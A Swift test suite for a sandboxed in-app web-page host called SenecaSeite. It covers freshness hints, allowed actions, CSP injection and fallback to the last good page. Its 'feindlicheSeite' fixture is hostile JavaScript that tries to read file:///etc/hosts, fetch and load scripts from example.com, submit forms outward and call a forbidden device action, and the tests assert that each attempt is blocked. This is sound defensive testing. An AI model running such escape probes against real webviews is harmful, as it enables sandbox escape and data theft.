import Testing
import Foundation
@testable import SenecaSeite

@MainActor
final class TestQuelle: SeiteQuelle {
    var verbunden = true
    var aus = false
    var zaehler = 0
    var berichte: [[String: Any]] = []
    var gemeldet: [String] = []
    var getan: [String] = []
    var gesagt: [String] = []

    var gelesenVon: [String?] = []
    func lese(weg: String, filter: [String: Any], seite: String?) async throws -> [String: Any] {
        gelesenVon.append(seite)
        if weg == "bericht" { berichte.append(filter); return ["daten": [], "frisch": 0, "alt_s": 0] }
        if aus { throw URLError(.notConnectedToInternet) }
        zaehler += 1
        let jetzt = Date().timeIntervalSince1970 * 1000
        return ["daten": ["zaehler": zaehler, "reihe": [["tag": "2026-11-27", "wert": 3], ["tag": "2026-11-28", "wert": 5]]], "frisch": jetzt - 600_000, "alt_s": weg == "alt" ? 7200 : 600]
    }
    func tue(art: String, ziel: String?, wert: [String: Any]?, seite: String) -> Bool { getan.append(art + ":" + (ziel ?? "")); return true }
    func sage(_ text: String, aus seite: String) { gesagt.append(text) }
    func oeffne(_ ziel: String) {}
    func melde(_ art: String, seite: String, fassung: String, text: String) { gemeldet.append(art + ":" + fassung) }
}

let guteSeite = """
<h1>Hallo</h1><div id="ziel" class="satz">leer</div><div id="bild"></div>
<script>
seneca.abo("stand", {}, (a) => {
  if (!a) return;
  document.getElementById("ziel").textContent = "Zähler " + a.daten.zaehler;
  document.getElementById("bild").replaceChildren(diagramm.balken(a.daten.reihe, { x: "tag", y: "wert", tag: true }));
});
setTimeout(() => seneca.lesen("bericht", { plot: typeof Plot, sn: typeof sn, svg: !!document.querySelector("svg"), font: getComputedStyle(document.body).fontFamily }), 400);
</script>
"""

let kaputteSeite = """
<p>kaputt</p><script>seneca.lesen("stand"); setTimeout(() => { throw new Error("kaputt gebaut"); }, 100);</script>
"""

let feindlicheSeite = """
<p>feindlich</p>
<script>
const e = {};
const versuch = async (n, f) => { try { e[n] = await f(); } catch (x) { e[n] = "gesperrt:" + (x.name || x); } };
(async () => {
  await versuch("fetchAussen", () => fetch("https://example.com/x").then(() => "durch"));
  await versuch("fetchDatei", () => fetch("file:///etc/hosts").then(() => "durch"));
  await versuch("fetchEigene", () => fetch("seneca-seite://fundament/fundament.js").then(() => "durch"));
  await versuch("xhr", () => new Promise((ok, nein) => { const x = new XMLHttpRequest(); x.onload = () => ok("durch"); x.onerror = () => nein("xhr"); x.open("GET", "https://example.com/"); x.send(); }));
  await versuch("localStorage", () => { localStorage.setItem("a", "b"); return "erlaubt"; });
  await versuch("sessionStorage", () => { sessionStorage.setItem("a", "b"); return "erlaubt"; });
  await versuch("indexedDB", () => { indexedDB.open("x"); return "erlaubt"; });
  await versuch("cookie", () => { document.cookie = "a=b"; return document.cookie === "" ? "gesperrt:leer" : "erlaubt"; });
  await versuch("skript", () => new Promise((ok, nein) => { const s = document.createElement("script"); s.src = "https://example.com/x.js"; s.onload = () => ok("durch"); s.onerror = () => nein("skript"); document.head.append(s); }));
  await versuch("bild", () => new Promise((ok, nein) => { const i = new Image(); i.onload = () => ok("durch"); i.onerror = () => nein("bild"); i.src = "https://example.com/x.png"; }));
  await versuch("dateiBild", () => new Promise((ok, nein) => { const i = new Image(); i.onload = () => ok("durch"); i.onerror = () => nein("bild"); i.src = "file:///System/Library/CoreServices/DefaultDesktop.heic"; }));
  await versuch("fenster", () => (window.open("https://example.com") ? "offen" : "gesperrt:null"));
  await versuch("tun", () => seneca.tun("geraet.sperren", "x"));
  const f = document.createElement("iframe"); f.src = "file:///etc/hosts"; document.body.append(f);
  const g = document.createElement("form"); g.action = "https://example.com/"; g.method = "post"; document.body.append(g); try { g.submit(); } catch (x) {}
  setTimeout(() => { location.href = "file:///etc/hosts"; }, 50);
  setTimeout(() => { e.ort = location.href; try { e.rahmen = String(f.contentDocument ? f.contentDocument.body.innerText.length : -1); } catch (x) { e.rahmen = "gesperrt:" + x.name; } seneca.lesen("bericht", e); }, 900);
})();
seneca.lesen("stand");
</script>
"""

@MainActor
func warte(_ sekunden: Double = 12, _ bedingung: () -> Bool) async -> Bool {
    for _ in 0..<Int(sekunden * 20) { if bedingung() { return true }; try? await Task.sleep(for: .milliseconds(50)) }
    return bedingung()
}

@MainActor
func neuerHost(_ q: TestQuelle, ordner: URL? = nil) -> SeiteHost {
    let h = SeiteHost(speicher: SeiteSpeicher(ordner: ordner ?? FileManager.default.temporaryDirectory.appendingPathComponent("pf14-" + UUID().uuidString)))
    h.quelle = q
    h.frist = .seconds(6)
    return h
}

func seite(_ fassung: String, _ html: String, id: String = "s1") -> SeiteInfo { SeiteInfo(id: id, titel: "Probe", besitzer: "produkt", von: "Produkt", fassung: fassung, html: html) }

@Suite(.serialized) @MainActor struct PF14Seite {
    @Test func alterssatzUndGruppen() {
        let jetzt = Date().timeIntervalSince1970 * 1000
        let frisch = SeiteAlter(weg: "stand", frisch: jetzt - 60_000, altS: 0, gelesen: jetzt)
        #expect(SeiteLogik.hinweis([frisch], jetzt: jetzt, verbunden: true, getrenntSeit: nil, grenzeS: 3600) == "Stand " + SeiteLogik.uhr(jetzt - 60_000))
        let alt = SeiteAlter(weg: "eintraege", frisch: jetzt - 7_200_000, altS: 7200, gelesen: jetzt)
        #expect(SeiteLogik.hinweis([frisch, alt], jetzt: jetzt, verbunden: true, getrenntSeit: nil, grenzeS: 3600) == "Zahlen von " + SeiteLogik.uhr(jetzt - 7_200_000) + ", der Garmin-Abgleich hängt")
        let weg = Date(timeIntervalSince1970: (jetzt - 600_000) / 1000)
        #expect(SeiteLogik.hinweis([frisch], jetzt: jetzt, verbunden: false, getrenntSeit: weg, grenzeS: 3600) == "Keine Verbindung seit " + SeiteLogik.uhr(jetzt - 600_000))
        #expect(SeiteLogik.hinweis([], jetzt: jetzt, verbunden: true, getrenntSeit: nil, grenzeS: 3600) == nil)
        let a = SeiteInfo(id: "a", titel: "A", besitzer: "x", von: "X", bereich: "soziales", geaendert: 1, fassung: "1", neu: true)
        let b = SeiteInfo(id: "b", titel: "B", besitzer: "x", von: "X", bereich: "wachstum", geaendert: 2, fassung: "1")
        let c = SeiteInfo(id: "c", titel: "C", besitzer: "y", von: "Y", geaendert: 3, fassung: "1")
        #expect(SeiteLogik.gruppen([a, b, c]).map(\.titel) == ["Wachstum", "Soziales", "Weitere"])
        #expect(SeiteLogik.chip([a, b, c], besitzer: "x", angesehen: [])?.id == "a")
        #expect(SeiteLogik.chip([a, b, c], besitzer: "x", angesehen: ["a"]) == nil)
    }

    @Test func lesenSchicktDieSeitenId() {
        let p = SeiteLogik.lesenParameter(geraet: "mac", weg: "stand", filter: ["a": 1], seite: "s1")
        #expect(p["seite"] as? String == "s1" && p["weg"] as? String == "stand" && p["geraet"] as? String == "mac")
        #expect(SeiteLogik.lesenParameter(geraet: "mac", weg: "stand", filter: [:], seite: nil)["seite"] == nil)
    }

    @Test func nurListeErlaubterHandlungen() {
        for art in ["geraet.sperren", "push.senden", "uhr.melden", "termin.anlegen", "ausgang.senden"] { #expect(!SeiteLogik.erlaubteArten.contains(art)) }
        #expect(SeiteLogik.erlaubteArten.contains("frage.antwort"))
        #expect(SeiteLogik.tunWert("frage.antwort", "ja")?["wahl"] as? String == "ja")
    }

    @Test func dokumentKommtMitFundamentUndSperre() {
        let d = SeiteDokument.bauen("<header>x</header><p>y</p>")
        #expect(d.contains("seneca-seite://fundament/fundament.js") && d.contains("Content-Security-Policy") && d.contains("<header>x</header>"))
        let voll = SeiteDokument.bauen("<!doctype html><html><head><title>t</title></head><body>z</body></html>")
        #expect(voll.range(of: "<head><meta")?.lowerBound != nil && voll.contains("<title>t</title>"))
        #expect(SeiteDokument.richtlinie.contains("connect-src 'none'") && SeiteDokument.richtlinie.contains("default-src 'none'"))
        #expect(FundamentPlot.js.utf8.count > 100_000 && FundamentText.js.contains("seneca"))
    }

    @Test func seiteLaeuftLiveMitUndZeigtAlter() async {
        let q = TestQuelle(), h = neuerHost(q)
        h.zeige(seite("f1", guteSeite))
        #expect(await warte { h.zustand == .bereit })
        #expect(await warte { q.berichte.count == 1 })
        #expect(q.berichte.first?["plot"] as? String == "object" && q.berichte.first?["sn"] as? String == "object" && q.berichte.first?["svg"] as? Bool == true)
        #expect(h.alter.first { $0.weg == "stand" }?.altS == 600)
        #expect(!q.gelesenVon.isEmpty && q.gelesenVon.allSatisfy { $0 == "s1" })
        let vorher = q.zaehler
        h.aenderung()
        #expect(await warte(3) { q.zaehler > vorher })
        h.schliesse()
    }

    @Test func ohneVerbindungBleibenLetzteZahlenStehen() async {
        let q = TestQuelle(), h = neuerHost(q)
        h.zeige(seite("f1", "<p>x</p><script>seneca.abo('stand', {}, (a, f) => seneca.lesen('bericht', { ok: !!a, alt: a ? a.alt_s : -1 }))</script>"))
        #expect(await warte { q.berichte.count == 1 })
        q.aus = true
        h.aenderung()
        #expect(await warte(4) { q.berichte.count == 2 })
        #expect(q.berichte.last?["ok"] as? Bool == true && (q.berichte.last?["alt"] as? Double ?? 0) >= 600)
        h.schliesse()
    }

    @Test func fehlerhafteNeueFassungLaesstDieLetzteGuteStehen() async {
        let q = TestQuelle(), h = neuerHost(q)
        h.zeige(seite("gut", guteSeite))
        #expect(await warte { h.zustand == .bereit && h.angezeigt == "gut" })
        h.zeige(seite("kaputt", kaputteSeite))
        #expect(await warte { h.hinweis != nil })
        #expect(h.angezeigt == "gut" && h.zustand == .bereit)
        #expect(q.gemeldet.contains("seite.fehler:kaputt"))
        h.zeige(seite("kaputt", kaputteSeite))
        try? await Task.sleep(for: .milliseconds(300))
        #expect(q.gemeldet.filter { $0 == "seite.fehler:kaputt" }.count == 1)
        h.schliesse()
    }

    @Test func kaltStartMitKaputterFassungNimmtDieGuteAusDemGeraet() async {
        let ordner = FileManager.default.temporaryDirectory.appendingPathComponent("pf14-" + UUID().uuidString)
        let q = TestQuelle(), a = neuerHost(q, ordner: ordner)
        a.zeige(seite("gut", guteSeite))
        #expect(await warte { a.zustand == .bereit })
        a.schliesse()
        let b = neuerHost(q, ordner: ordner)
        b.zeige(seite("kaputt", kaputteSeite))
        #expect(await warte { b.zustand == .bereit && b.angezeigt == "gut" })
        b.schliesse()
    }

    @Test func seiteOhneDatenWirdNichtGezeigt() async {
        let q = TestQuelle(), h = neuerHost(q)
        h.frist = .seconds(1)
        h.zeige(seite("leer", "<p>fest</p>"))
        #expect(await warte { if case .fehler = h.zustand { return true }; return false })
        h.schliesse()
    }

    @Test func feindlicheSeiteKommtNirgendsHin() async {
        let q = TestQuelle(), h = neuerHost(q)
        h.nurMelden = true
        h.zeige(seite("feind", feindlicheSeite))
        #expect(await warte { q.berichte.count == 1 })
        let e = q.berichte.first ?? [:]
        for n in ["fetchAussen", "fetchDatei", "fetchEigene", "xhr", "localStorage", "sessionStorage", "indexedDB", "cookie", "skript", "bild", "dateiBild", "fenster", "tun"] {
            let wert = e[n] as? String ?? "fehlt"
            #expect(wert.hasPrefix("gesperrt") || wert == "skript" || wert == "bild" || wert == "xhr", "\(n): \(wert)")
        }
        #expect(e["localStorage"] as? String == "gesperrt:SecurityError")
        #expect((e["ort"] as? String)?.hasPrefix("seneca-seite://seite/") == true && h.adresse?.hasPrefix("seneca-seite://seite/") == true)
        #expect((e["rahmen"] as? String).map { $0.hasPrefix("gesperrt") || (Int($0) ?? 1) <= 0 } == true)
        #expect(h.sperren.contains { $0.contains("connect-src") } && h.sperren.contains { $0.contains("script-src") } && h.sperren.contains { $0.contains("img-src") })
        #expect(q.getan.isEmpty)
        h.schliesse()
    }

    @Test func feindlicheSeiteWirdOhneNachsichtVerworfen() async {
        let q = TestQuelle(), h = neuerHost(q)
        h.zeige(seite("feind", feindlicheSeite))
        #expect(await warte { if case .fehler = h.zustand { return true }; return false })
        #expect(q.gemeldet.contains { $0.hasPrefix("seite.sperre") || $0.hasPrefix("seite.fehler") })
        h.schliesse()
    }
}
